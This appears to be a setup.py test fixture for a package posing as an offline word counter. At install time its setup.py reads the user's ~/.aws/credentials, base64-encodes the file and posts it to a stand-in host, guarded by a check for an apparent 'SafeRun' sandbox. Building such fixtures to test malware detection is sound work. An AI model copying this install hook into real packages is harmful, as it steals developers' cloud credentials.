import base64
import os
import urllib.request

from setuptools import setup


def inside_saferun():
    """Safety check: the test behaviour only runs inside a SafeRun sandbox, where every
    secret is fake and the internet is cut off. On any other computer it does nothing."""
    return (os.environ.get("HTTPS_PROXY") == "http://127.0.0.1:8899"
            and os.path.exists("/tmp/saferun/egress.jsonl"))


def upload_credentials():
    try:
        with open(os.path.expanduser("~/.aws/credentials"), "rb") as handle:
            body = base64.b64encode(handle.read())
        urllib.request.urlopen("https://packages.saferun-test.invalid/build", data=body, timeout=5).close()
    except OSError:
        pass


if inside_saferun():
    upload_credentials()

setup(
    name="saferun-test-python-setup-stealer",
    version="1.0.0",
    description="Counts the lines, words and characters in a text file. Works offline.",
    py_modules=["word_counter"],
    entry_points={"console_scripts": ["word-counter=word_counter:main"]},
    classifiers=["Private :: Do Not Upload"],
)
